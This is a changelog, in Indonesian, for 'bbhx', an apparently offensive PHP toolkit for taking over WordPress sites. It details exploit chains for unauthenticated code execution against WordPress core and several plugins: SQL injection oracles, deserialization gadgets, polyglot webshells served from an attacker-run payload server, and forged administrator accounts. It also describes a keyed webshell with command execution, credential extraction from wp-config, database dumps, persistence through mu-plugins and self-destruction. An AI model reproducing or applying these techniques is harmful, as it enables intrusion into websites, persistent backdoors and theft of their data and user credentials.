    - `wpadmin&u=&p=[&e=&role=]` → bikin user via `wp_insert_user` (default role administrator, email default `<login>@<host>.local` — host tanpa port); JSON `{ok, id, user_login, user_email, roles}`.
    - `wpplugins` → `get_plugins()` + `active_plugins`; JSON `{ok, count, items:[{file, name, version, active}]}`.
    - `wpcli&c=<args>` → jalanin `wp` (PATH) / `php wp-cli.phar` (docroot / naik 5 level / temp) `--path=<ABSPATH> <args>`; JSON `{ok, cmd, output}`; kalau wp-cli gak ketemu → error jujur.
    - `dump[&t=tabel1,tabel2]` → dump SQL (`CREATE TABLE` + `INSERT`, `SHOW TABLES`, `MYSQLI_USE_RESULT`, flush tiap 500 row); error DB → JSON 500.
  - **Panel**: JS pakai `U(q)` (`?bbhx=<q>&k=<K>`), `var K='<key>'`; semua fetch (cmd/ls/read/write/upload/rm/mkdir/sql/php/info/persist/selfdestruct) ikut bawa `k`. Tanpa `k` → 403.
- **CLI baru** (`bbhx.php`, `lib/commands.php`):
  - `upgrade` → upgrade shell lama (v2; atau v3 kalau `--force`) di target jadi v3: baca `?bbhx=info` → tulis payload v3 (kunci baru) ke file shell sendiri via `?bbhx=write` (base64 form POST) → verifikasi `shell_version=3` + `verify_shell` → state diperbarui (`key` + `sv=3`). Kalau in-place gagal (mis. opcache/izin), fallback tulis file baru `bbhx-<8hex>.php` di folder yang sama → verify → state pindah ke URL baru → shell lama dihapus via `rm`. Shell v1 (tanpa `info`) gagal jujur → pasang ulang.
  - `wpadmin [--wp-user U] [--wp-pass P] [--wp-email E] [--wp-role R]` (default: login `bbhx_<6hex>` + password acak 16 hex + role administrator) → cetak kredensial.
  - `wpplugins`, `wpcli --cmd "plugin list"`, `dump [--tables a,b] [--out FILE]` (default `bbhx_dump_<host>.sql`).
  - `panel`: lookup kunci dari `--key` / state (kalau URL cocok) → URL panel + `&k=`; 403 → pesan jelas (butuh `--key`). `cmd`/`info`/`shell`/`exploit` nampilin `shell v3 (engine)`; `shell`/`exploit`/`panel` nampilin URL panel ber-kunci.
  - Opsi baru: `--key`, `--force`, `--tables`, `--wp-user`, `--wp-pass`, `--wp-email`, `--wp-role`.
- **Selftest** 41 cek hijau: tambah cek `shell_code` v3 (kunci di payload, `shell_version => 3`, FFI/COM, aksi dump/wpadmin/wpplugins/wpcli, `U(q)` + `K`), `shell_stamp`, `shell_url_action` dengan `k`, runtime (`info` `shell_version=3` + `key_required=1`, panel tanpa k → 403, panel dengan k → HTML, raw cmd tanpa k tetap jalan).
- **Tes lab** (WordPress 7.0.1 + MariaDB, Apache 8081; shell v2 plugin `bbhxshell` di state lama): `upgrade` in-place v2 → v3 OK (`shell v3 aktif (exec_engine=shell_exec)`), state dapat `key` + `sv=3`; panel tanpa k → 403, dengan k → HTML; `upgrade` lagi → "sudah v3"; `upgrade --force` → kunci baru, kunci lama → 403; `info` nampilin `shell: v3 | exec_engine=shell_exec | panel_key=ya`; `panel` OK; `wpplugins` (akismet, hello); `wpadmin` bikin `bbhx_t1` → login `wp-login.php` 302 → dashboard 200 → user dihapus via `sql`; `wpadmin` default email `<login>@127.0.0.1.local`; `wpcli --cmd "plugin list"` OK (wp-cli.phar di docroot); `dump` 174 KB / 12 tabel (CREATE+INSERT `wp_users`) + `dump --tables wp_options` 1 tabel; `ls`, `sql`, `cmd` tetap OK. Catatan: upgrade in-place nimpa file shell → kalau shell-nya file plugin, header plugin ikut hilang (gak terdaftar di `get_plugins`, shell tetap jalan lewat URL). **Belum dites**: `disable_functions` beneran di PHP Apache (baru harness CLI: popen dkk disabled → proc_open fallback; semua disabled → pesan jujur), FFI/COM beneran (di mesin tes ekstensi ffi/com gak ada), `wpadmin` di shell v2 (pesan upgrade), `dump` di DB besar.

### v2.9.0 — webshell v2: panel web + exec engine + file manager/DB/PHP + CLI shell

- **Payload webshell di-upgrade jadi bbhx shell v2** (`lib/shell.php:shell_code()`, single-file ~34 KB, PHP 7.2+, tetap kompatibel `?bbhx=<command>`):
  - **Exec engine**: fallback `shell_exec` → `exec` → `system` → `passthru` → `popen` → `proc_open` (hormat `disable_functions`); aksi `cmd&c=<cmd>[&cwd=<dir>]`; command mentah `?bbhx=<cmd>` juga dukung `&cwd=`.
  - **Aksi bawaan** (param GET/POST): `panel` (HTML UI dark theme: tab Terminal, Files, Database, PHP, Info), `info` (JSON server/PHP/OS + wp-config: DB_NAME/USER/PASS/HOST, prefix, `wp_version`, ekstensi, `disable_functions`, `open_basedir`, disk), `ls&d=`, `find&d=&q=` (wildcard `*`/`?` atau substring), `read&f=[&b64=1]` (maks 4 MB), `download&f=`, `write&f=&d=<base64>` (atau body POST mentah), `upload&d=[&name=]` (multipart field `file`), `rm&f=[&r=1]`, `mkdir&d=`, `rename&f=&t=`, `chmod&f=&m=`, `sql&q=` (mysqli via wp-config.php; SELECT → kolom+rows maks 2000, exec → affected+insert_id), `php&c=<base64>` (eval, output ditangkap), `persist[&f=]` (copy payload ke `wp-content/mu-plugins/bbhx-persist.php` atau path custom), `selfdestruct&confirm=1`.
  - **Panel**: 100% inline (tanpa CDN / aset eksternal), fetch ke endpoint yang sama (`?bbhx=cmd|ls|read|write|upload|rm|mkdir|sql|php|info|persist|selfdestruct`); **tanpa login** — siapa pun yang tahu URL panel bisa pakai (sama seperti `?bbhx=<cmd>`).
  - **Builder ikut upgrade**: `plugin_zip_file()` (plugin `bbhxshell`, header `Version: 2.0`), `editor_snippet()` / `editor_inline_snippet()` / `inject_snippet()` (snippet = shell v2 tanpa `<?php`, kondisi `if (isset($_GET['bbhx']) || isset($_POST['bbhx']))` → exit), dan `ap_tail_code()` (polyglot ActivityPub/GravityForms/WP Rocket sekarang bawa shell v2, `<?php ... ?>` di ekor; `ob_end_clean` buang prefix biner).
- **CLI action baru** (`bbhx.php`, `lib/commands.php`, helper `shell_url_action()` / `shell_resolve()` / `print_table_rows()`):
  - `panel` → cek `<shell>?bbhx=panel` hidup, cetak URL panel.
  - `info` → `?bbhx=info` diringkas (PHP/SAPI/OS, user/cwd, server/doc_root, self, ekstensi, disable_functions, open_basedir, limits, disk, WP version, wp-config path, DB name@host user/pass, prefix).
  - `ls --dir DIR`, `sql --sql "SELECT ..."` (tabel rata kolom; `exec` → affected/insert_id), `pull --remote PATH [--out FILE]` (download binary via `?bbhx=download`), `push --local FILE [--remote PATH]` (multipart upload via `?bbhx=upload`; remote default = nama file di cwd shell).
  - `cmd` nambah opsi `--cwd DIR`; `cmd`/`panel`/`info`/`ls`/`pull`/`push`/`sql` pakai `shell_resolve()` (state cache → verify → acquire_shell).
  - Output `shell` / `exploit`: baris `info : PHP ... | user | WP ... | SAPI` (dari `?bbhx=info`, cuma kalau shell v2; shell lama gak nampilin apa-apa) + URL `panel:` dan `info:`.
- **Selftest** nambah 4 cek (total **40 cek**): penanda shell v2, `shell_url_action`, `inject_snippet` (setelah `declare`, file tanpa `<?php`, lint), runtime payload (`info` JSON + `panel` HTML lewat CLI).
- **Tes lab** (WordPress 7.0.1 + MariaDB 10.4, Apache 8081): shell v2 di `wp-content/uploads/bbhx-v2-test.php` → 38 cek HTTP ALL PASS (raw cmd, cmd+cwd, info [`wp_version` 7.0.1, `db_name` wp2lab, prefix `wp_`, `db_user` root, `self_url`], panel HTML, ls, write base64, write raw body biner, read/b64, download+header, download missing → 404, find wildcard, mkdir, rename, chmod, upload multipart biner, rm file, rm recursive, sql select `wp_users`/`siteurl` + error JSON, php eval, persist → `mu-plugins/bbhx-persist.php` jalan via URL → selfdestruct butuh `confirm=1` lalu terhapus, read missing → 404 JSON). CLI: `info`, `panel`, `ls`, `sql`, `push`, `pull`, `cmd --cwd` OK via `--shell-url` maupun state cache; `shell -U admin -P admin123` (wp2shell → plugin zip) → shell v2, `info : PHP 8.2.12 | bravo | WP 7.0.1 | apache2handler`, `panel aktif`. Shell lama di cache (sebelum v2) tetap jalan untuk `?bbhx=<cmd>`; action baru (`info`/`panel`/`sql`/`ls`/`pull`/`push`) gagal jujur dengan saran pasang ulang. **Belum dites**: `disable_functions` beneran (baru jalur fallback code), `open_basedir` ketat, MySQL user tanpa hak CREATE/ALTER, panel di browser HP, polyglot ActivityPub/GF/WPR end-to-end dengan shell v2 (inject lint OK, `ap_tail_code` = shell v2 + `?>`).

### v2.8.0 — modul core `wp2shell` (CVE-2026-63030 + CVE-2026-60137)

- **Modul core unauth baru `wp2shell`** (`lib/mod-wp2shell.php`, fungsi prefix `w2s_`) — pre-auth RCE WordPress **core** 6.9.0–6.9.4 & 7.0.0–7.0.1 (fixed 6.9.5 / 7.0.2): gabungan **CVE-2026-63030** (REST batch route confusion) + **CVE-2026-60137** (SQLi `author__not_in` lewat parameter `author_exclude`):
  - **Syarat target**: MySQL/MariaDB (query pakai `information_schema`, `@var`, `IF()`, hex literal `0x...`), object cache **non-persistent** (in-request), REST batch endpoint terbuka (`/wp-json/batch/v1` atau `/?rest_route=/batch/v1`), minimal 1 post/page published buat trigger oEmbed lokal. SQLite / persistent object cache / WAF → oracle gagal jujur (warning + return false).
  - **Rantai** (port dari Metasploit `modules/exploits/multi/http/wp_batch_desync_rce.rb` ke PHP murni):
    1. **Deteksi endpoint batch**: POST `{"requests":[]}` → `207 {"responses":[]}` (coba `/wp-json/batch/v1` dulu, fallback `/?rest_route=/batch/v1`).
    2. **Blind oracle SQLi**: outer batch `{"requests":[{"method":"POST","path":"///"},{"method":"POST","path":"/wp/v2/posts","body":{"requests":[inner]}},{"method":"POST","path":"/batch/v1","body":{"requests":[]}}]}` → inner GET (`/wp/v2/widgets?author_exclude=<SQL>&per_page=500&orderby=none` carrier; blind pakai `/wp/v2/users?author_exclude=<SQL>`) ke-desync ke handler posts collection → scalar `author_exclude` masuk mentah ke `author__not_in` → `1=1` true / `1=2` false.
    3. **Baca prefix + admin ID**: UNION ALL 23 kolom (schema `wp_posts`) → `WP_Post` palsu `post_title = marker + hex(value)` → `w2s_extract()`; prefix dari `information_schema.tables ... right(table_name,5)='users'`, admin ID dari `usermeta` capabilities `%administrator%`.
    4. **Seed oEmbed**: cari URL post published (`w2s_find_embed_url()`: REST posts `link`, fallback `/?p=<id>`), forge post berisi 4 `[embed width="500" height="750"]<url>#<token>N[/embed]` → render bikin 4 post `oembed_cache` (key `md5(url . serialize(attrs))`), ID-nya dibaca lewat UNION.
    5. **Poison graph 7 row** (`w2s_build_poison_rows()`): changeset future `customize_changeset` dengan `user_id` = admin asli + `nav_menu_item[<id>]` (`object_id` inner id) + 2 pasang parent cycle (`outer_id`/`inner_id`, status `parse`/`request`) → customizer publish changeset → `wp_set_current_user(admin)` → cycle kedua `do_action('parse_request')` → `rest_api_loaded()` replay `/batch/v1` sebagai admin → tail `POST /wp/v2/users` bikin administrator baru (`wp_svc_<8hex>`, password random, email `<user>@bbhx.local`).
    6. **Konfirmasi**: `201` di nested `responses[1].body.responses`; fallback `wp_login()` akun baru. Kredensial masuk antrian login → `plugin zip upload` → `wp-content/plugins/bbhxshell/bbhxshell.php` (tipe `[admin baru via wp2shell]`).
  - **Jujur**: kalau `201` gak kebaca & login gagal → warning "akun admin … tidak terkonfirmasi" + return false. **Efek samping permanen**: 4 post `oembed_cache` + 1 `customize_changeset` + 1 akun admin.
  - **Deteksi versi core**: `vuln_db()['core']` sekarang punya entri `min`/`max`: 6.9.0–6.9.4 & 7.0.0–7.0.1 (CVE-2026-63030 + CVE-2026-60137, `SQLi -> RCE`) + 6.8.0–6.8.5 (CVE-2026-60137, `SQLi` doang); `vuln_hits()` dukung field `min`; `w2s_version_affected()` (chain RCE) & `w2s_version_sqli_only()` (6.8.x); di luar rentang modul gak dipanggil (`acquire_shell()` cek versi dulu).
  - **Cek umum**: `misc_checks()['rest_batch']` (POST `{"requests":[]}` → `207` + `responses`); `cmd_vuln()` nampilin `REST batch endpoint aktif (/batch/v1) — core 6.9.0-6.9.4 / 7.0.0-7.0.1 = wp2shell`.
  - **acquire_shell()**: blok wp2shell jalan setelah plugin unauth, sebelum ACF Extended/TEC; `$w2sCreds` digabung ke `$combos` dan label source `[admin baru via wp2shell]`.
  - **selftest** nambah 4 cek (total **36 cek**): versi core + hit `min`/`max`, payload builders (`w2s_uri_encode`, row 23 kolom hex, outer+inner batch desync, oembed key/embed), poison graph 7 row `UNION ALL`, parser (`w2s_decode_union`, `w2s_nested_responses`, `w2s_batch_ok`).
  - **Tes lab** (WordPress 7.0.1 + MariaDB 10.4 XAMPP, Apache 8081): plain (`?rest_route=/batch/v1`, `?p=1`) & pretty (`/wp-json/batch/v1`, `/hello-world/`) dua-duanya end-to-end — oracle SQLi → prefix `wp_` → admin ID 1 → 4 `oembed_cache` → admin `wp_svc_*` → login → plugin zip → `cmd whoami` OK. WP 7.2 (lab plugin lama) di luar rentang → `vuln` cuma nampilin info batch endpoint, modul skip. **Belum dites**: SQLite, persistent object cache, WordPress 6.9.x, 6.8.x SQLi-only, multisite, situs tanpa post published, target di balik WAF.

### v2.7.0 — modul Gravity Forms + WP Rocket (CVE-2026-125812)

- **Modul unauth baru `gravityforms`** — upload file tanpa login lewat form Gravity Forms yang punya field **File Upload** (fitur lama GF; gate ekstensi beda per versi):
  - **Discovery**: `bbhx_page_urls()` → halaman yang memuat `gform` → `gf_parse_forms()` ambil `form_id` (`data-formid`), `action`, hidden input (`state_<form>` dll), isian required (dummy heuristik), field file (`input_<N>` single **atau** div plupload `gform_multifile_upload_<form>_<field>` + `data-settings` JSON: endpoint `/?gf_page=<upload_slug>`, `multipart_params` + nonce `_gform_file_upload_nonce_<form>_<field>`, `filters`, `disallowed_extensions`). Hash direktori form `<form_id>-<wp_hash>` diambil dari `state_<form>` (base64 JSON publik di halaman) — URL mendarat deterministik.
  - **Dua jalur upload**:
    - **async multifile** (`multipleFiles=true`): POST multipart ke `site_url/?gf_page=<upload_slug>` isi `multipart_params` + `gform_unique_id` + `original_filename` + `name` + file → response JSON `{"status":"ok","data":{"temp_filename":"gf_<32rand>.<ext>"}}` → file nyangkut di `uploads/gravity_forms/<form>-<hash>/tmp/`.
    - **sync submit** (form biasa): POST ke `action` isi `gform_submit=<form>`, `is_submit_<form>=1`, hidden input + dummy required + `input_<field>=@payload` → file dipindah ke `uploads/gravity_forms/<form>-<hash>/<y>/<m>/<nama asli>.<ext>` (counter `1`,`2` kalau bentrok; URL diprobe beberapa bulan).
  - **Gate ekstensi**: deny-list GF (`php`, `phtml`, `php3-6`, `html`, `phar`, dll) + dari **3.2.2** (CVE-2026-19513 ditambal) `wp_check_filetype()` wajib punya ext+type mimes WP → `.php`/`.phtml`/`.php7`/`.php8`/`.svg` ditolak kecuali site nambah `upload_mimes`; sync juga `check_type_and_ext` → payload harus **polyglot** (image valid + tail `<?php ... ?>`, pakai 1×1 JPEG/PNG/GIF/WebP valid). Rung: `php`, `phtml`, `php7`, `php8`, `pht`, `shtml`, `jpg`, `webp`, `png`, `gif`, `txt`, `svg` — disaring `gf_filter_rungs()` sesuai allowedExtensions/disallowed field.
  - **Jujur**: `.php`/handler PHP yang beneran dieksekusi → `verify_shell` sukses; kalau yang mendarat cuma polyglot image statis → warning **"file MENDARAT tapi TIDAK dieksekusi sbg PHP"** + stop di rung pertama yang mendarat (gak ngaku shell). Modul tetap dicoba di versi ≥ 3.2.2 dengan catatan `knownPatched`.
- **Modul unauth baru `wp-rocket`** — CVE-2026-125812 (WP Rocket ≤ 3.24.1, patched 3.24.2):
  - **Payload server TLS pure PHP** (baru — ActivityPub pakai `php -S` HTTP): `try_wprocket()` nyalain `stream_socket_server('ssl://...')` + cert self-signed (openssl; fallback `openssl.cnf` di Windows, cert di-cache 30 hari di temp, file script unik). Port **443 → 8080 → 80**; orphan yang `/p.css`-nya memuat `BBHX_WPR_CSS` dipakai ulang; `--wpr-url` buat server manual. Server serve `/p.css` (CSS `body{background:url(https://<host>/bbhx.php)}`) + `/bbhx.php` (payload shell).
  - **Beacon**: nonce + `ajax_url` + `url` + `processed_extensions` diambil dari inline `var rocket_beacon_data = {...}` (homepage; kalau gak ada — mis. cache lama — cari halaman lain). POST `admin-ajax.php` `action=rocket_beacon` (hook nopriv) + `results={"preload_fonts":["<base>/p.css?x=//fonts.googleapis.com/css2?family=Pwn.<ext>"]}` → row `wp_wpr_preload_fonts` (kunci url+is_mobile; `ext` dari `processed_extensions`, default `woff2`).
  - **Download & tulis**: render fresh halaman → `PreloadFonts` nyuntik `<link rel=preload as=font href=<cssUrl>>` → `Fonts` (`host_fonts_locally`) download CSS → ambil `url(https://...)` = `https://<payload>/bbhx.php` → download font → **nulis ngikut path + ekstensi URL apa adanya** ke `wp-content/cache/fonts/<blogid>/google-fonts/fonts/bbhx.php`. URL shell diturunkan dari atribut `data-wpr-hosted-gf-parameters` (ganti `/css/<hash>.css` → `/fonts/bbhx.php`), fallback probe `/wp-content/cache/fonts/{1,2,3}/google-fonts/fonts/bbhx.php`.
  - **Syarat**: WP Rocket aktif, option `auto_preload_fonts` + `host_fonts_locally` ON (meta generator nyebut `wpr_auto_preload_fonts`/`wpr_host_fonts_locally`), halaman cacheable punya beacon (kalau semua URL udah punya row beacon, nonce diambil dari halaman lain; kalau homepage di-cache WPR sebelum row ada → purge/rerun), target bisa nge-reach payload server. Cert self-signed bisa ditolak target dengan `https_ssl_verify` ketat.
- **Deteksi versi**: `gravityforms` dari `change_log.txt` (heading `### X | tanggal`; premium tanpa `readme.txt`), main file `gravityforms.php`; `wp-rocket` dari `<meta name="generator" content="WP Rocket X">` (sekaligus dihitung plugin terpasang), main file `wp-rocket.php`.
- `vuln_db()` nambah `gravityforms` max `3.2.1` (CVE-2026-19513, `Upload -> File write/RCE-ish`) dan `wp-rocket` max `3.24.1` (CVE-2026-125812, `Beacon -> RCE`); `probe_plugin_files()` nambah dua slug itu.
- `acquire_shell()`: `gravityforms` + `wp-rocket` masuk antrian unauth setelah `activitypub`; `wp-rocket` juga butuh payload server bbhx (lihat `--wpr-url`).
- `selftest` nambah 10 cek (total **32 cek**): matching versi GF/WPR, `gf_state_hash`, `gf_parse_forms` single + multifile, `gf_filter_rungs`, parser async + polyglot JPEG, `wpr_beacon_data`, derivasi hosted-link → font URL, lint server TLS. `ap_kill()` diperbaiki: `taskkill /F /T` dijalankan **sebelum** `proc_close` biar anak `php -S`/TLS server gak jadi orphan di Windows.
- **Efek samping**: 1 entry Gravity Forms per submit rung yang mendarat + file polyglot di `uploads/gravity_forms/`; beacon WP Rocket nambah row `wp_wpr_preload_fonts` + file cache di `wp-content/cache/fonts/<blogid>/google-fonts/` (CSS + shell).

### v2.6.0 — modul ActivityPub (CVE-2026-131965) + payload server built-in

- **Modul unauth baru** buat `activitypub` ≤ 9.4.3 (patched di 9.4.4: cache cuma nyimpan jpg/png — `OUTPUT_FORMATS`):
  - **Rantai**: komentar anonymous berisi block `wp:activitypub/emoji {"url":"<payload>"}` -> redirect moderation-preview -> komentar ke-render (`comment_text` -> `Comment::render_blocks()` priority 5 -> `render_emoji_block()`) -> URL payload lewat filter `activitypub_remote_media_url` (context `emoji`) -> `Emoji::import()` -> **remote media cache** nge-download payload dan nyimpan di `wp-content/uploads/activitypub/emoji/<host payload>/<md5(url path)>.<ext>`.
  - **Kenapa `.php` bisa lolos**: core `download_url()` nge-rename temp file ngikut filename `Content-Disposition` -> temp jadi `<n a's>.php`. `validate_mime_type()` ActivityPub lolos semua (finfo `image/webp`, `getimagesize`, `file_is_displayable_image`, `wp_check_filetype_and_ext`) tapi Method 4 (rename ke ekstensi mime) **gagal**: `<n a's>.php` -> `<n a's>.webp` = n+5 karakter — n=251 -> 256 > limit komponen 255. `optimize_image()`: editor **bisa load** webp-nya tapi `save()` ke nama 256 char juga gagal (`WP_Error`) -> balikin file apa adanya -> `cache()` nyimpan sbg `<hash>.php` = **webshell polyglot** (byte WebP di depan + `<?php ... ?>` di ekor; handler `?bbhx=` + `ob_end_clean` buat buang prefix biner).
  - **Payload server built-in** (baru di bbhx — modul lain murni request/response): `try_activitypub()` nyalain `php -S 0.0.0.0:<port>` + router generated yang serve `/p/<n>` = polyglot + header `Content-Type: image/webp` + `Content-Disposition: attachment; filename=<n a's>.php`. Port: **8080 atau 80** (`wp_http_validate_url`/`http_allowed_safe_ports` = 80/443/8080 + port site). Host payload = IP lokal yang bisa dijangkau target (localhost -> `127.0.0.1`; remote -> trik UDP socket `socket_getsockname`, fallback `gethostbyname(gethostname())`). Port yang udah serve payload (orphan run sebelumnya) **dipakai ulang**; port yang dijawab server lain (mis. WP di 8080) di-skip. Matinya: `proc_terminate` + `taskkill /F /T` (Windows).
  - **Ladder n** = `[251, 222, 200, 150, 100, 50, 25, 10]`: n=251 pas limit komponen 255 (`.php` 255 lolos, `.webp` 256 gagal — Linux/macOS/Docker + Windows yang toleran long path); n=222 buat Windows MAX_PATH 260 + tempdir 33 karakter (`C:\Users\<u>\AppData\Local\Temp`); rung berikutnya buat tempdir panjang (n = 255 − len(tempdir)). Rung yang mendarat `.webp`/`.jpg` = rename gak gagal di FS target -> rung berikutnya. Comment flood WP = 15 detik (`wp_throttle_comment_flood`) -> sleep 16 detik antar rung + retry sekali kalau kena 429.
  - **Opsi baru `--ap-url URL`**: payload server manual (kalau target gak bisa balik ke mesin bbhx — mis. remote di balik NAT). Server user harus serve `/p/<n>` dengan payload + header CD yang sama.
  - Verifikasi: URL cache **deterministik** (`md5(path)` + direktori = host payload) — parse `<img class="emoji">` dari HTML preview cuma fallback (pending comment + anonim = walker kses nge-strip tag).
- `vuln_db()` nambah `activitypub` max `9.4.3` (CVE-2026-131965, tipe `Comment -> Upload/RCE`); `probe_plugin_files()` nambah `activitypub.php`; versi dari `Stable tag` readme.txt.
- `acquire_shell()`: activitypub masuk antrian `$unauth` (setelah ninja-forms-uploads) — shell langsung, bukan kredensial.
- `selftest` nambah 2 cek: matching versi `activitypub` (9.4.3 kena; 9.4.4/9.5.0 aman) dan builder (`ap_polyglot` magic RIFF/WEBP + tail `<?php` bbhx, lint router generated, URL cache `md5(path)`, parser img emoji). Total jadi **22 cek**.
- **Efek samping**: 1 komentar per rung (author `bbhx-ap<n>-<hex>`) nempel di post; file cache `<md5>.php` nyangkut di `uploads/activitypub/emoji/<host>`; proses payload server bisa jadi orphan setelah run (diserve ulang = dipakai lagi run berikutnya).

### v2.5.0 — split code ke `lib/` + modul The Events Calendar (CVE-2026-78006 / CVE-2026-78159)

- **Refactor: `bbhx.php` di-split** (monolith 2567 baris → entry 166 baris + 11 file di `lib/`). Perilaku **identik** (selftest 20 cek hijau sebelum/sesudah). Struktur baru:

  | File | Isi |
  |---|---|
  | `bbhx.php` | entry: globals + `require lib/*.php` + parse args + dispatch (+ token lane `wp`/`php2shell`, menu interaktif kalau tanpa argumen) |
  | `lib/core.php` | helper, tema output blood & neon (banner skull+logo tagline `WP / PHP2SHELL`, kotak alert `bbhx_box`, `col()` 256-color, `head_text`), class `Http`, state/verify, page helper (`bbhx_fetch_page`, `bbhx_page_urls`) |
  | `lib/menu.php` | lane `wp`/`php2shell`: `bbhx_lane_resolve()` (token lane + validasi action), `bbhx_menu_*` (prompt + helper proof `cmd>path` / fetch `/p1`), `bbhx_interactive()` (menu interaktif pilih lane → URL → action/mode → opsi) |
  | `lib/shell.php` | payload webshell + builder zip (plugin/revslider) + editor snippet |
  | `lib/recon.php` | recon WP (plugin/theme/user/uploads) + `vuln_db` + `vuln_hits` + probe |
  | `lib/auth.php` | brute login (xmlrpc multicall / wp-login) + `wp_login` |
  | `lib/mod-basic.php` | modul unauth: wp-file-manager (elFinder), wp-symposium, simple-file-list, revslider |
  | `lib/mod-pe.php` | modul unauth: PRO Elements / Elementor Pro (CVE-2026-32475) |
  | `lib/mod-forms.php` | modul unauth: Forminator (CVE-2026-15748), Ninja Forms File Uploads (CVE-2026-0740), ACF Extended (CVE-2025-13486) |
  | `lib/mod-tec.php` | **modul unauth baru: The Events Calendar (CVE-2026-78006/78159)** |
  | `lib/login.php` | strategi pasca-login: REST media, plugin zip, theme/plugin editor |
  | `lib/acquire.php` | orchestrator `acquire_shell()` |
  | `lib/commands.php` | action CLI: scan/vuln/enum/brute/shell/cmd/panel/info/ls/pull/push/sql/dump/wpadmin/wpusers/wpuserdel/wpplugins/wpplugin/wpthemes/wpposts/wppost/wpconfig/wpcli/upgrade/ics/hfe/stack/php2shell/auto/exploit/selftest (+ selftest lane/menu) |

  Semua function tetap global; `bbhx.php` me-require semua module dulu baru main. Gak butuh Composer — cukup clone repo (atau copy `bbhx.php` + `lib/`) terus `php bbhx.php ...`.

- **Modul unauth baru** buat `the-events-calendar` ≤ 6.17.3 — **dua rantai** sama-sama tanpa login, sama-sama nyampe ke `wp_update_user` (reset password admin), terus akun itu dipakai di tahap login + pasang shell:
  - **Syarat**: plugin aktif, ada **halaman event** (post `tribe_events` single, V2 template) yang **komentarnya aktif & ke-render** (`showComments`), dan theme classic (block theme yang ngambil alih template biasanya gak ngeloop `do_blocks()` atas komentar).
  - **Delivery**: komentar anonymous isinya block `wp:legacy-widget` (`idBase: tribe-widget-events-list`) + `instance.encoded = base64(serialize(payload))`. POST ke `wp-comments-post.php` → WP redirect ke **moderation-preview URL** (`?unapproved=N&moderation-hash=..`) → komentar pending kita ke-render tanpa approve. Template V2 TEC nge-`do_blocks()` atas HTML komentar, dan `enable_rendering_widget_copied()` nge-**forge `wp_hash` integrity** → core legacy-widget mau `unserialize()` instance kita.
  - **Rantai A — object injection (CVE-2026-78006)**: payload = `a:2:{i:0;<gadget>i:1;X}` (ekor invalid biar `is_safe_widget_instance()` balikin `false` → guard lolos, tapi magic method `__unserialize()` tetep kepanggit saat core unserialize beneran). Gadget = `Tribe\Events\Collections\Lazy_Post_Collection` → `custom_unserialize()` → `array_map($callback, $ids)`; bbhx isi `callback = wp_update_user`, `ids = [['ID'=>1..3,'user_pass'=><pass random>]]` → password admin di-reset ke password yang **lo tau**.
  - **Rantai B — callable "classes" map (CVE-2026-78159)**: payload plain-array `a:1:{s:7:"classes";a:3:{...}}` (lolos guard jujur) → `Element_Classes::parse_array()` manggil value yang `is_callable()` → `wp_update_user(['ID'=>true,'user_pass'=>true])` → password admin jadi **"1"**. Rantai B butuh widget query kosong biar sub-template `messages.php` ke-load → tool naruh `&tribe_paged=99` di preview URL.
  - **Verifikasi**: `wp_login()` pakai password hasil reset (rantai A: pass random; rantai B: `1`). Rantai A dicoba dulu; kalau gagal (mis. gadget dibatasi) baru rantai B. Tipe shell dikasih label `[admin di-reset via the-events-calendar]`.
  - **Versi ≥ 6.17.3.1**: `6.17.3.1+` = callable/gadget dibatasi (cuma Closure & callback `get_post dkk`), `6.17.4.1+` = guard-nya beneran ditambal → modul warning "udah ditambal" + skip. Versi ≥ 6.17.4 technically masih kena object-injection guard-bypass (78006) tapi gadget/callback-nya udah dibatasi, jadi gak ada jalur RCE buat tool.
  - **Gotcha yang ketemu di lab**: preview URL dari redirect mengandung fragment `#comment-N` — kalau `&tribe_paged=99` di-append mentah-mentah, dia nyangkut di fragment & diabaikan WP → `messages.php` gak ke-load → rantai B gagal. Fix: strip fragment dulu (`tec_render_preview()`).

- `vuln_db()` nambah `the-events-calendar` max `6.17.3` (CVE-2026-78006, tipe `Comment -> Admin/RCE`); `probe_plugin_files()` nambah `the-events-calendar.php`.
- `acquire_shell()`: blok `the-events-calendar` (setelah acf-extended, sebelum login) — kredensial admin hasil reset digabung ke antrian login (`$combos`) alongside acf-extended.
- `selftest` nambah 2 cek: matching versi `the-events-calendar` (6.17.3 kena; 6.17.3.1/6.17.4.1 aman) dan builder `tec_widget_instance()` (gadget object ekor-invalid + callable plain-array). Total jadi **20 cek**.

### v2.4.0 — modul ACF Extended (CVE-2025-13486)

- **Modul unauth baru** buat `acf-extended` 0.9.0.5 – 0.9.1.1 (butuh plugin aktif + ACF Pro, dan **halaman yang nge-render form ACF Extended**):
  - Step 1: cari halaman yang bocorin nonce (`bbhx_page_urls()`: home, REST `pages`/`posts`, fallback link homepage + sitemap; maks 60 URL) → `GET` → ambil `nonce` + `acf_version` dari inline script `acf.data = {...}` (`"nonce":"<hex>","acf_version":"X.Y.Z"`). Nonce `acf_nonce` ini sama buat semua visitor anonim (uid 0, valid 12–24 jam), jadi gak perlu cookie/login.
  - Step 2: `POST /wp-admin/admin-ajax.php` (hook `wp_ajax_nopriv_acfe/form/render_form_ajax`): `action=acfe/form/render_form_ajax`, `nonce`, `form[render]=wp_insert_user`, `form[user_login]`, `form[user_email]`, `form[user_pass]`, `form[role]=administrator`.
  - Kenapa jalan: `render_form_ajax()` → `acfe_form($form)` → `prepare_form()` ngecek `is_callable($form['render'])` lalu manggil `call_user_func_array($form['render'], array($form))` → `wp_insert_user($form)` **bikin user administrator baru** tanpa login. (Response-nya HTML form `<form ... class="acfe-form">`, bukan JSON.)
  - Step 3: verifikasi dengan login pakai akun baru (`wp_login`), lalu akun itu masuk antrian kredensial → jalur login + pasang shell yang sama (`REST media upload` → `plugin zip upload` → `theme editor` → `plugin editor`). Jadi modul ini **auth bypass → admin dulu**, shell didapat lewat plugin zip upload (`wp-content/plugins/bbhxshell/bbhxshell.php`); tipe shell di output dikasih label `[admin baru via acf-extended]`.
  - Versi ≥ 0.9.2: langsung warning "sudah ditambal" + skip. Kalau versi gak kebaca / readme dipalsuin, request AJAX ke plugin 0.9.2 dibales HTTP 400 `0` → login gagal → modul lapor jujur akun gak dibuat.
  - Tanpa halaman form (nonce gak ketemu): modul lapor `nonce acf_nonce gak ketemu di halaman mana pun` dan gagal, gak maksa.
- `vuln_db()` nambah `acf-extended` max `0.9.1.1` (CVE-2025-13486, tipe `Auth Bypass -> RCE`); `probe_plugin_files()` nambah `acf-extended.php`; versi dari `Stable tag` di `readme.txt`.
